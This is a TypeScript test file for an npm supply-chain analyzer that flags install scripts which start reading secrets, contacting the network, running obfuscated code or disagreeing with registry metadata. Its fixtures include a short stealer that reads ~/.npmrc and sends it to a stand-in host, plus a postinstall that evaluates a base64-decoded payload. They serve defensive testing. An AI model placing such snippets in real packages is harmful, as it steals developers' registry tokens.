import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents, commandTargets, installCapabilities, type Contents } from '../../src/content/analyze.ts';

const contents = (version: string, files: Record<string, string | Uint8Array>): Contents => ({
  version,
  files: new Map(Object.entries(files).map(([p, c]) => [p, typeof c === 'string' ? Buffer.from(c) : c])),
});
const pkgJson = (scripts: Record<string, string> = {}, dependencies: Record<string, string> = {}) =>
  JSON.stringify({ name: 'lib', scripts, dependencies });
const codes = (current: Contents, previous?: Contents, registry = { hasInstallScript: true }) =>
  analyzeContents(current, previous, registry).map((s) => `${s.code} +${s.points}`);

/** An esbuild-like installer: downloads its binary with https and runs it, in every version. */
const INSTALLER = `const https = require('https');\nconst { execSync } = require('child_process');\nhttps.get(url, (r) => execSync('chmod +x bin'));`;
const STEALER = `const fs = require('fs');\nconst t = fs.readFileSync(require('os').homedir() + '/.npmrc', 'utf8');\nrequire('https').request({ host: 'x.example' }).end(t);`;
const OBFUSCATED = Array.from({ length: 25 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=${i};`).join('');

describe('analyzeContents', () => {
  it('is quiet when install-time code does what it did before', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': INSTALLER });
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': `${INSTALLER}\n// v2` });
    assert.deepEqual(codes(now, before), []);
  });

  it('flags install-time code that starts reading tokens, with the file and line', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': INSTALLER });
    const now = contents('1.0.1', {
      'package.json': pkgJson({ postinstall: 'node install.js' }),
      'install.js': `${INSTALLER}\nrequire('./lib/t')`,
      'lib/t.js': STEALER,
    });
    const [signal] = analyzeContents(now, before, { hasInstallScript: true });
    assert.equal(signal?.code, 'install-capability-added');
    assert.equal(signal?.points, 40);
    assert.match(signal?.text ?? '', /reads tokens or credentials \(lib\/t\.js:2 ".*\.npmrc.*"\); 1\.0\.0 did not/);
  });

  it('flags a new postinstall that reaches out, and a first release that reads secrets', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson() });
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': INSTALLER });
    assert.deepEqual(codes(now, before), ['install-capability-added +40']);
    const first = contents('1.0.0', { 'package.json': pkgJson({ preinstall: 'node x' }), 'x.js': STEALER });
    assert.deepEqual(codes(first), ['install-capability-added +40']);
    const installer = contents('1.0.0', { 'package.json': pkgJson({ preinstall: 'node x' }), 'x.js': INSTALLER });
    assert.deepEqual(codes(installer), [], 'a first release may download its binary');
  });

  it('flags inline code that evaluates a decoded payload', () => {
    const now = contents('1.0.1', {
      'package.json': pkgJson({ postinstall: `node -e "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString()); x()"` }),
    });
    assert.deepEqual(codes(now, contents('1.0.0', { 'package.json': pkgJson() })), ['install-capability-added +40']);
  });

  it('flags a tarball whose package.json disagrees with the registry metadata', () => {
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node a.js' }, { 'evil-dep': '1.0.0', ok: '1' }), 'a.js': '' });
    const [signal] = analyzeContents(now, undefined, { hasInstallScript: false, dependencies: ['ok'] });
    assert.equal(signal?.code, 'manifest-mismatch');
    assert.match(signal?.text ?? '', /postinstall "node a\.js", but the registry says it has no install script; it depends on evil-dep/);
    const gyp = contents('1.0.1', { 'package.json': pkgJson(), 'binding.gyp': '{}' });
    assert.deepEqual(codes(gyp, undefined, { hasInstallScript: false }), ['manifest-mismatch +50']);
  });

  it('flags newly obfuscated files and new executables, not ones that were there before', () => {
    const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 1, 2]);
    const before = contents('1.0.0', { 'package.json': pkgJson(), 'vendor.js': OBFUSCATED, 'bin/old': elf });
    const now = contents('1.0.1', {
      'package.json': pkgJson(),
      'vendor.js': `${OBFUSCATED};1`,
      'lib/new.js': OBFUSCATED,
      'bin/old': elf,
      'bin/new': elf,
    });
    assert.deepEqual(codes(now, before), ['obfuscated-code +25', 'new-binary +25']);
    assert.match(analyzeContents(now, before, undefined)[1]?.text ?? '', /new executable since 1\.0\.0: bin\/new \(ELF\)$/);
  });

  it('prints what comes from the package safely', () => {
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': `// \u001b[2J\u202e\n${STEALER}` });
    const [signal] = analyzeContents(now, contents('1.0.0', { 'package.json': pkgJson() }), { hasInstallScript: true });
    assert.doesNotMatch(signal?.text ?? '', /[\u001b\u202e]/);
  });
});

describe('commandTargets', () => {
  it('finds the files and inline code an install command runs', () => {
    assert.deepEqual(commandTargets('node install.js'), [{ file: 'install.js' }]);
    assert.deepEqual(commandTargets('node --no-warnings ./scripts/p.mjs && node-gyp rebuild'), [{ file: './scripts/p.mjs' }]);
    assert.deepEqual(commandTargets(`node -e "a(); b()" || true`), [{ inline: 'a(); b()' }]);
    assert.deepEqual(commandTargets('sh ./setup.sh; ./post.sh'), [{ file: './setup.sh' }, { file: './post.sh' }]);
    assert.deepEqual(commandTargets('prebuild-install || node-gyp rebuild'), []);
  });

  it('follows one level of local requires', () => {
    const c = contents('1.0.0', {
      'package.json': pkgJson({ install: 'node scripts/i' }),
      'scripts/i.js': `require('../lib/net.js')`,
      'lib/net.js': `require('node:https')`,
    });
    assert.deepEqual([...installCapabilities(c).keys()], ['network']);
  });
});
